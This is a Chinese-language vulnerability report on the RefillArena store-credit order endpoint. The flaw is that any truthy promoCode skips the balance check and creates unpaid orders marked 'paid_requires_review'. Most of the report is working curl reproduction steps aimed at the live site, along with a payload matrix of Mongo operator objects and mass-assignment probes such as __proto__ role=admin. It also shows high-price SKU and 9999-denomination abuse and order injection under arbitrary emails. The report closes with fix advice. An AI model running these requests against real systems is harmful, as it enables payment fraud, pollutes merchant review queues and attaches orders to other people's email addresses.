# RefillArena POST /api/orders/store-credit：promoCode 任意真值跳过 store-credit 余额校验，零支付落单 paid_requires_review

> 一句话：store-credit 下单分支对 `promoCode` 只做 JS truthiness 判断，不做类型/结构校验。前端真实形态 `promoCode=null` 会触发 Mongoose `$set` 的 email 路径冲突 → 400；把 `promoCode` 换成**任意真值**（`{}` / `[]` / `true` / `1` / `"X"` / `"TELEGRAM5"` / Mongo 操作符对象均可）→ 202 真实建单，并且整段 store-credit 额度校验被跳过，订单落库为 `paid_requires_review` / `payment_amount_usd=null` / `storeCreditAppliedUsd=0`。最高价 SKU 与 variable 任意面额均成立。**但 cards[] 恒空、零交付物，不构成获卡闭环（medium）。**

## 一、结论表

| 观测 | 结果 |
|---|---|
| `promoCode: null`（前端 checkout chunk 真实形态） | `400` / 72B `{"error":"Updating the path 'email' would create a conflict at 'email'"}` |
| `promoCode: {}`（唯一改动） | `202` / 141B `{"message":"order created successfully","data":{"order_id":"<8位hex>","payment_link":"/thank-you?orderId=...","store_credit_applied":0}}` |
| 该单 `payment_status` | `paid_requires_review`（不是 pending/init） |
| `payment_gateway` / `payment_amount_usd` | `"Store Credit"` / `null` |
| `storeCreditAppliedUsd` / `storeCreditStatus` | `0` / `"none"` |
| `createdAt` → `updatedAt` | 晚约 900ms（服务端确有一次状态写入） |
| 余额校验对照 | `promoCode=null + storeCreditUsd=-1.2` → 400 `Your store credit does not cover this order.`；`promoCode={}` + 同参数 → 202 且抵扣 0 |
| 账号 store credit 余额 | 全程 `availableUsd=0`、`lifetimeEarned/Spent=0`，无任何变动 |
| 交付面 | `GET /api/users/order-details` → `cards: []`、`"Order not ready yet, please contact us"` |

**定性**：支付校验缺失 + 订单状态机语义缺陷。因无交付物，不是获卡闭环，severity=medium。

## 二、前置条件

1. 一个有效 NextAuth 会话（`__Secure-next-auth.session-token`）。匿名同请求 → `400` / 54B `{"error":"You must be logged in to use store credit."}`（端点有身份约束，不是零鉴权）。
2. 一个真实在售 productId（24 位 hex，从前端 bundle / 商品页现取，SKU 会上下架轮换，别抄死值）。
3. 请求体其余字段与前端 checkout 逐字一致（`region` / `acceptedTerms` / `termsVersion` 等）。
4. **必须直连**：`curl --noproxy '*'` 或 `requests(trust_env=False)`。该站经平台代理 TLS 握手失败；走代理得到假阴性或响应形态被改写。
5. 无需任何 store credit 余额（0 即可），无需真实支付，无需打开 payment_link。

## 三、复现步骤

```bash
B=https://refillarena.com
JAR=jar.txt                       # 自有账号的 NextAuth cookie jar
PID=66215f8fa7fd7a887daf3604      # 示例 SKU，复用时现取
MAIL='<own@example.com>'

BODY='{"cartItems":[{"productId":"'$PID'","productValue":"<规格文案>","productQuantity":1,"productType":"fixed","amount":null}],"email":"'$MAIL'","affiliateCode":null,"referrer":null,"region":"WW","promoCode":null,"storeCreditUsd":0,"acceptedTerms":true,"termsVersion":"v1"}'
```

### 0) 会话与余额基线

```bash
curl -sS --noproxy '*' -b $JAR "$B/api/auth/session"
# 期望 200 role=user
curl -sS --noproxy '*' -b $JAR "$B/api/user/store-credit"
# 期望 200 availableUsd=0 / lifetimeEarnedUsd=0 / lifetimeSpentUsd=0
```

### 1) 基线：证明门存在（应失败）

```bash
curl -sS --noproxy '*' -b $JAR -X POST "$B/api/orders/store-credit" \
  -H 'Content-Type: application/json' -d "$BODY" -w '\nHTTP %{http_code} %{size_download}B\n'
# HTTP 400 72B
# {"error":"Updating the path 'email' would create a conflict at 'email'"}
```

### 2) 核心一发：promoCode 由 null 改成任意真值

```bash
BODY2=${BODY/'"promoCode":null'/'"promoCode":{}'}
curl -sS --noproxy '*' -b $JAR -X POST "$B/api/orders/store-credit" \
  -H 'Content-Type: application/json' -d "$BODY2" -w '\nHTTP %{http_code} %{size_download}B\n'
# HTTP 202 141B，返回 order_id；payment_link 只是站内相对路径 /thank-you?orderId=...，未对接任何支付商
```

### 3) 读回落库状态（关键判据）

```bash
curl -sS --noproxy '*' -b $JAR "$B/api/orders/<order_id>"
# 200：payment_status="paid_requires_review"、payment_gateway="Store Credit"、
# payment_amount_usd=null、externalPaymentAmountUsd=0、subtotalAmount=<SKU价>、processingFee=0、
# storeCreditAppliedUsd=0、storeCreditStatus="none"、approval_status="not_required"、__v=0、
# updatedAt 比 createdAt 晚数百 ms
```

三个「没付钱」铁证：`payment_amount_usd=null`（金额链路被跳过）、`storeCreditAppliedUsd=0` + `storeCreditStatus="none"`（未消费余额）、`payment_gateway="Store Credit"`（凭空指定网关）。

### 4) 证明「被跳过的额度校验」真实存在（必做对照）

```bash
# 4a 负控：promoCode=null + storeCreditUsd=-1.2 → 400 / 56B
#     {"error":"Your store credit does not cover this order."}
# 4b 绕过：promoCode={} + storeCreditUsd=-1.2 → 202 建单，storeCreditAppliedUsd=0
# 4c 复读 /api/user/store-credit：前后恒 availableUsd=0（无抵扣、无负扣）
```

若 4a 也是 202，说明该版本没有余额校验分支，本条「跳过额度校验」的部分不成立，只能算乱序建单。

### 5) 高价值 SKU / 可变面额

```bash
# 全目录最高价 fixed SKU（示例 Razer Gold Global 500 USD，目录价 530.4）
#   → 202，回读 subtotalAmount=530.4、paid_requires_review、approval_status="not_required"
# 同 SKU qty=2（1060.8）→ 400 "Your Order amount exceeded the maximum amount"（总价上限存在，别误判为全量放行）
# variable SKU（示例 Nordstrom Rack）+ amount=9999
#   → 202，落库 products[].amount=9999、subtotalAmount=5.15、order_description="1x of undefined <品牌>"；
#     GET /api/orders/{ObjectId}/invoice → 200 PDF，面额 9999 原样印在发票上（面额与实付彻底解耦）
```

### 6) 订单归属 email 任意指定

```bash
# 同一 body，仅 email 改为目标邮箱（可用自己的第二邮箱验证）
#   → 202 建单，回读 client_email 原样为指定值、payment_status=paid_requires_review
```

即零支付订单可写入任意邮箱名下（订单列表按 email 归属时可见）。**验证时只用自有邮箱，不要写真实买家邮箱。**

### 7) 交付面（证明不是获卡闭环）

```bash
curl -sS --noproxy '*' -b $JAR "$B/api/users/order-details?order_id=<order_id>"
# 200 / 115B
# [{"status":0,"productId":"...","cards":[],"message":"Order not ready yet, please contact us"}]
```

## 四、判据矩阵：是 truthiness 短路，不是 NoSQL 注入

同一请求体只改 `promoCode` 取值，逐组回读：

| 分组 | 取值 | 结果 |
|---|---|---|
| falsy | `null` / `""` / `0` / `false` | 全部 400 / 72B conflict |
| truthy | `{}` / `[]` / `true` / `1` / `"X"` / `" "` / `"TELEGRAM5"` | 全部 202 |
| truthy（Mongo 操作符形态） | `{"$ne":null}` / `{"$ne":""}` / `{"$gt":""}` / `{"$exists":true}` / `{"$regex":".*"}` / `{"$regex":"^T"}` / `{"$regex":"^TELEGRAM"}` / `{"$in":["TELEGRAM5"]}` / `{"$nin":[]}` / `{"$size":0}` / `{"code":"TELEGRAM5"}` / `{"code":{"$ne":null}}` | 全部 202，回读订单逐字段同形 |

**判读**：若服务端把 promoCode 当 Mongo 选择器，`$regex` / `$gt` / `$exists` 等必然产生不同命中结果；实测 19 组零分叉 → 真实缺陷是「任意真值触发跳过校验的分支」，NoSQL 选择器注入结论为**阴性**。

**写面阴性（25 组，逐组回读）**：`payment_status="delivered"/"paid"`、`payment_amount_usd=0`、`externalPaymentAmountUsd=0`、`storeCreditAppliedUsd=1.2`、`storeCreditStatus="applied"`、`approval_status="approved"`、`requestId="HACKED-0001"`、`cards=[{cardCode:"TEST1234",pin:"0000"}]`、`cardCodes=["TEST1234"]`、`subtotalAmount=0`、`payment_gateway="NOWPAYMENTS"`、7 字段组合，以及 `{"email.foo":"bar"}`、`{"user.email":"x@y.z"}`、`{"payment_status.x":"1"}`、`{"__proto__":{"role":"admin"}}`、`{"role":"admin"}`、`{"emailVerified":true}`、`{"points":100000}`、`{"availableUsd":100}`、`{"storeCredit":100}`、`{"zzz_probe":"MARKER"}` → 全部 202 建单但回读恒为服务端原值；`/api/auth/session` 前后恒 role=user/emailVerified=false，余额恒 0，订单 28 字段中不出现 `zzz_probe`。⇒ **不存在任意字段写面，请求体不是整体展开进 `$set`**；conflict 只来自特定的 email 路径构造。

## 五、影响面与边界

- **可重复**：同一请求连发多次稳定复现（多个独立 order_id），非瞬时态。
- **最高价 SKU 可通过**：530.4 USD 单笔 → 202 paid_requires_review；仅 1060.8 被总价上限拦截。
- **variable 面额与实付解耦**：`amount=9999` 原样落库并印进 PDF 发票。
- **归属任意指定**：client_email 由请求体决定，可向任意邮箱名下注入零支付订单。
- **无交付物**：全部 12+ 笔单 `cards[]` 恒空、order-details 恒 "Order not ready yet"，未进入 delivered，零交付物 → 定 medium 而非 critical。
- 实际危害：① 无支付批量制造 `paid_requires_review` 订单，污染/淹没人工审核队列（审核侧若按 payment_status 放行即成为发卡路径，需后台侧单独验证）；② 支付状态字段可被非支付路径写入，状态机语义不可信；③ 入参无 schema 校验，同类 mass-assignment/类型混淆面值得继续扫。

## 六、失败时的常见原因

1. **promoCode 还是 null / 不传 / falsy 值** → 400 conflict。必须是 truthy；`{}` 即可。但注意：这是服务端 truthiness 判断，不代表任意 JSON 对象有特殊语义。
2. **无会话 / 会话过期** → 400 / 54B `You must be logged in to use store credit.`，别误判成通道关闭。
3. **走了代理** → 该站 TLS 握手失败或响应被改写；一律 `--noproxy '*'` 直连。
4. **productId 失效 / 价格字段不匹配** → 商品不存在类 400；先从前端 bundle / 商品页现取。
5. **拿到 202 但 payment_status 仍是 pending** → 站点版本不同或该网关未接同一分支；以读回订单为准，不要只看建单响应。
6. **202 且 cards 非空** → 说明存在另一条履约链路，需单独评估（那种情况才可能是 critical）。
7. **空车（cartItems=[]）** → 500 `Something went wrong, please try again later`，是另一分支，别与 conflict 混淆。
8. **拿 202 就当获卡成功** → 必须查 `/api/users/order-details`；cards=[] 即未履约。

## 七、修复建议

- `promoCode` 严格 schema：只允许 `null | string`，显式拒绝 object/array；用显式 `if (promoCode != null)` 而非 truthiness。
- `$set` 前字段白名单，禁止 `...req.body` 展开；或把内嵌 `user.email` 与外层 `email` 改名去重。
- `payment_status` 只允许由带签名校验的支付回调推进，建单时固定为 `init/pending`。
- store-credit 额度校验必须在建单前无条件执行，不能放在 promoCode 分支内。

## 八、与历史条目的关系

- **kb#836**（negative）：曾判定「store-credit 抵扣链路因 Mongo $set email 冲突全线不可用，别再花预算」。本条是绕法增量：只改 `promoCode` 类型即可越过同一冲突门并真实建单。
- **kb#27361 原 finding 1706**：首次发现 `promoCode={}` 可 202 建单，但遗留问题「`promoCode={}` + `storeCreditUsd>0` 是否同样放行」未验证。
- **本次 finding 1718 的增量**：① 证明是任意真值（19 组矩阵，非 `{}` 特有），排除 NoSQL 注入；② 证明余额校验真实存在且被整段跳过（负值对照）；③ 最高价 SKU 530.4 与 variable amount=9999 均可；④ 归属 email 任意指定；⑤ 25 组 mass-assignment 全阴性。